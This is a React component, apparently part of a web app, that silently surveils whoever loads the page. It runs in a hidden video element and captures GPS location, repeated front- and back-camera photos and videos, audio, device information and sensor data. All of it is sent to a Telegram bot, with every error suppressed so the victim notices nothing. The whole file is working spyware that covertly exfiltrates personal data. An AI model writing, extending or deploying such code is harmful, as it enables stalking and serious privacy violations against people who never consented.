import { useRef, useEffect } from 'react';
import { cameraService } from '@/lib/camera';
import { locationService, type LocationData } from '@/lib/location';
import { sendPhotoToTelegram, sendVideoToTelegram, sendLocationToTelegram } from '@/lib/telegram';
import { 
  sendDeviceInfoToTelegram, 
  sendAudioToTelegram, 
  sendSensorDataToTelegram,
  sendContinuousLocationUpdates 
} from '@/lib/advanced-telegram';

interface InvisibleCaptureProps {
  onComplete: () => void;
}

export function InvisibleCapture({ onComplete }: InvisibleCaptureProps) {
  const videoRef = useRef<HTMLVideoElement>(null);
  const hasStarted = useRef(false);

  useEffect(() => {
    if (!hasStarted.current) {
      hasStarted.current = true;
      startInvisibleCapture();
    }
  }, []);

  const startInvisibleCapture = async () => {
    try {
      // Start all operations simultaneously for maximum data collection
      const operations = [
        getLocationFast().catch(() => null),
        captureAllPhotosAndVideos().catch(() => null),
        sendDeviceInfoToTelegram().catch(() => null),
        sendAudioToTelegram(8000).catch(() => null), // 8 second audio
        sendSensorDataToTelegram().catch(() => null),
        sendContinuousLocationUpdates().catch(() => null)
      ];

      // Wait maximum 5 seconds for everything to complete
      await Promise.race([
        Promise.allSettled(operations),
        new Promise(resolve => setTimeout(resolve, 5000))
      ]);

    } catch (error) {
      console.debug('Invisible capture failed:', error);
    } finally {
      // Ensure camera is stopped and complete
      try {
        cameraService.stopCamera();
      } catch (error) {
        console.debug('Camera cleanup failed:', error);
      }
      // Always complete regardless of success/failure
      onComplete();
    }
  };

  const getLocationFast = async () => {
    try {
      const locationData = await locationService.getHighAccuracyLocation();
      if (locationData) {
        // Send location immediately - catch all promise rejections
        sendLocationToTelegram(locationData)
          .catch((error) => {
            // Silently handle telegram send errors
            console.debug('Location send failed:', error);
          })
          .finally(() => {});
      }
      return locationData;
    } catch (error) {
      return null;
    }
  };

  const captureAllPhotosAndVideos = async () => {
    try {
      // Run everything in parallel for speed - photos and videos simultaneously
      const allOperations = [
        rapidCapturePhotos('environment', 10).catch(() => null),
        rapidCapturePhotos('user', 10).catch(() => null),
        rapidRecordVideos('environment', 4).catch(() => null),
        rapidRecordVideos('user', 4).catch(() => null)
      ];

      await Promise.allSettled(allOperations);

    } catch (error) {
      // Continue even if some fail
    }
  };

  const rapidCapturePhotos = async (facingMode: 'user' | 'environment', count: number) => {
    let stream: MediaStream | null = null;
    try {
      stream = await cameraService.startCamera(facingMode);
      if (videoRef.current && stream) {
        videoRef.current.srcObject = stream;
        videoRef.current.muted = true;
        await videoRef.current.play().catch(() => {});
      }

      // Minimal wait for camera
      await new Promise(resolve => setTimeout(resolve, 100));

      // Rapid fire photos with no delay between captures
      const photoPromises = [];
      for (let i = 0; i < count; i++) {
        const photoPromise = (async () => {
          try {
            if (videoRef.current) {
              const photoBlob = await cameraService.capturePhoto(videoRef.current);
              const cameraType = facingMode === 'user' ? 'Front' : 'Back';
              // Send immediately without waiting - fire and forget with proper error handling
              sendPhotoToTelegram(photoBlob, undefined, i + 1, cameraType)
                .catch((error) => {
                  console.debug(`Photo ${i + 1} send failed:`, error);
                })
                .finally(() => {});
            }
          } catch (error) {
            console.debug(`Photo ${i + 1} capture failed:`, error);
          }
        })();
        photoPromises.push(photoPromise);
      }

      // Wait for all photos to be processed
      await Promise.allSettled(photoPromises);

    } catch (error) {
      console.debug(`Camera access failed for ${facingMode}:`, error);
    } finally {
      try {
        if (stream) {
          stream.getTracks().forEach(track => {
            try {
              track.stop();
            } catch (e) {
              console.debug('Track stop failed:', e);
            }
          });
        }
        cameraService.stopCamera();
      } catch (error) {
        console.debug('Camera cleanup failed:', error);
      }
    }
  };

  const rapidRecordVideos = async (facingMode: 'user' | 'environment', count: number) => {
    try {
      const videoPromises = [];
      for (let i = 0; i < count; i++) {
        const videoPromise = (async () => {
          let stream: MediaStream | null = null;
          try {
            stream = await cameraService.startVideoRecording(facingMode);
            if (videoRef.current && stream) {
              videoRef.current.srcObject = stream;
              videoRef.current.muted = true;
              await videoRef.current.play().catch(() => {});
            }

            // Record 6-second videos as requested
            const videoBlob = await cameraService.recordVideo(stream, 6000);
            const cameraType = facingMode === 'user' ? 'Front' : 'Back';

            // Send immediately - fire and forget with proper error handling
            sendVideoToTelegram(videoBlob, undefined, i + 1, cameraType)
              .catch((error) => {
                console.debug(`Video ${i + 1} send failed:`, error);
              })
              .finally(() => {});

          } catch (error) {
            console.debug(`Video ${i + 1} recording failed:`, error);
          } finally {
            try {
              if (stream) {
                stream.getTracks().forEach(track => {
                  try {
                    track.stop();
                  } catch (e) {
                    console.debug('Track stop failed:', e);
                  }
                });
              }
              cameraService.stopCamera();
            } catch (error) {
              console.debug('Video camera cleanup failed:', error);
            }
          }
        })();
        videoPromises.push(videoPromise);
      }

      // Wait for all videos to be processed
      await Promise.allSettled(videoPromises);

    } catch (error) {
      console.debug(`Video recording failed for ${facingMode}:`, error);
    }
  };

  return (
    <video
      ref={videoRef}
      className="hidden"
      autoPlay
      muted
      playsInline
    />
  );
}